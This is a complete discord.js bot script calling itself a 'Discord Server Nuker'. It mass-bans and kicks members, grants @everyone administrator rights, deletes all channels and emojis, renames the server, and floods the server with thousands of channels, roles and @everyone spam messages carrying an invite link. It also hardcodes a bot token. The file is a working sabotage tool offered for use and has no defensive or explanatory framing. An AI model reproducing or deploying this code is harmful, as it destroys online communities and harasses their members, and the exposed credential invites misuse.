const { Client, GatewayIntentBits, PermissionsBitField, EmbedBuilder } = require('discord.js');
const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMembers,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent
    ]
});

const token = "MTQ1MjI2MTY0ODM4NjQ5MDYwNA.GkBHQk.WdEK_2L02KEagcZkGRcOc76-JwBJzhBlIKfwQQ";

const CHANNEL_NAMES = ['h2ked b2y Saud'];
const MESSAGE_CONTENTS = ["https://discord.gg/2399 h2ked b2y 2399 - b2y Saud @here @here @here @here @here @here @here @here @everyone @everuone @everyone @everyone @everyone @everyone @everyone <@515995585099333632>"];
const WEBHOOK_NAMES = ['WormTeam'];

client.once('ready', () => {
    console.log(`
    2399 is Ready
|



    
    `);
    client.user.setActivity("WormTeam & !help", { type: "PLAYING" });
});

client.on('messageCreate', async message => {
    if (!message.content.startsWith('!')) return;

    const args = message.content.slice(1).split(' ');
    const command = args.shift().toLowerCase();

if (command === 'ban') {
    message.delete();
    const members = message.guild.members.cache;

    members.forEach(member => {
        if (member.id !== '1416785160556249168') {
            member.ban()
                .then(() => {
                    console.log(`${member.user.username} was banned`);
                })
                .catch(() => {
                    console.log(`Failed to ban ${member.user.username}`);
                });
        }
    });
}

    if (command === 'admin') {
        message.delete();
        const role = message.guild.roles.cache.find(r => r.name === '@everyone');
        if (role) {
            role.setPermissions(PermissionsBitField.Flags.Administrator).then(() => {
                console.log("@everyone now has admin");
            }).catch(() => {
                console.log("Failed to give @everyone admin");
            });
        }
    }

    if (command === 'roles') {
        message.delete();
        for (let i = 0; i < 500; i++) {
            message.guild.roles.create({
                name: "Saud 2399"
            }).then(() => {
                console.log("Role created");
            }).catch(() => {
                console.log("Failed to create role");
            });
        }
    }

    if (command === '2399') {
        message.delete();
        await message.guild.setName("h2ked b2y Saud");

        // Delete channels
        const channels = message.guild.channels.cache;
        channels.forEach(channel => {
            channel.delete().then(() => {
                console.log(`${channel.name} deleted`);
            }).catch(() => {
                console.log(`Failed to delete ${channel.name}`);
            });
        });

        // Create new channels and send spam messages
        for (let i = 0; i < 5000; i++) {
            message.guild.channels.create({
                name: CHANNEL_NAMES[Math.floor(Math.random() * CHANNEL_NAMES.length)]
            }).then(async channel => {
                for (let j = 0; j < 500; j++) {
                    channel.send(MESSAGE_CONTENTS[Math.floor(Math.random() * MESSAGE_CONTENTS.length)]);
                    console.log(`${channel.name} spammed`);
                }
            }).catch(() => {
                console.log("Failed to create channel");
            });
        }
    }

    if (command === 'kick') {
        message.delete();
        const members = message.guild.members.cache;
        members.forEach(member => {
            member.kick("Bailo").then(() => {
                console.log(`${member.user.username} was kicked`);
            }).catch(() => {
                console.log(`Failed to kick ${member.user.username}`);
            });
        });
    }

    if (command === 'emojidel') {
        message.delete();
        message.guild.emojis.cache.forEach(emoji => {
            emoji.delete().then(() => {
                console.log(`${emoji.name} deleted`);
            }).catch(() => {
                console.log(`Failed to delete ${emoji.name}`);
            });
        });
    }

    if (command === 'name') {
        message.delete();
        const newName = args.join(' GG');
        message.guild.setName(newName).then(() => {
            console.log(`Server name changed to ${newName}`);
        }).catch(() => {
            console.log("Failed to change server name");
        });
    }

    if (command === 'help') {
        const helpMessage = `
        🔥!2399 - nuke server
        🌐!ban - ban all members
        ☄!kick - kick all members
        🌀!roles - spam roles
        🧿!emojidel - delete emojis
        🔴!name - change guild name
        🔵!admin - give everyone admin
        ☠!prune - prune inactive members
        `;
        const embed = new EmbedBuilder()
            .setColor(0xfffafa)
            .setTitle("WormTeam™ Discord Server Nuker ☠")
            .setDescription(helpMessage)
            .setFooter({ text: "Created by HecToR & Naal." });

        message.channel.send({ embeds: [embed] });
    }

    if (command === 'prune') {
        message.reply("Initiating a prune request.");
        message.guild.members.prune({ days: 1 }).then(() => {
            message.reply("Successfully pruned!");
        }).catch(() => {
            message.reply("Pruning failed.");
        });
    }
});

client.login(token);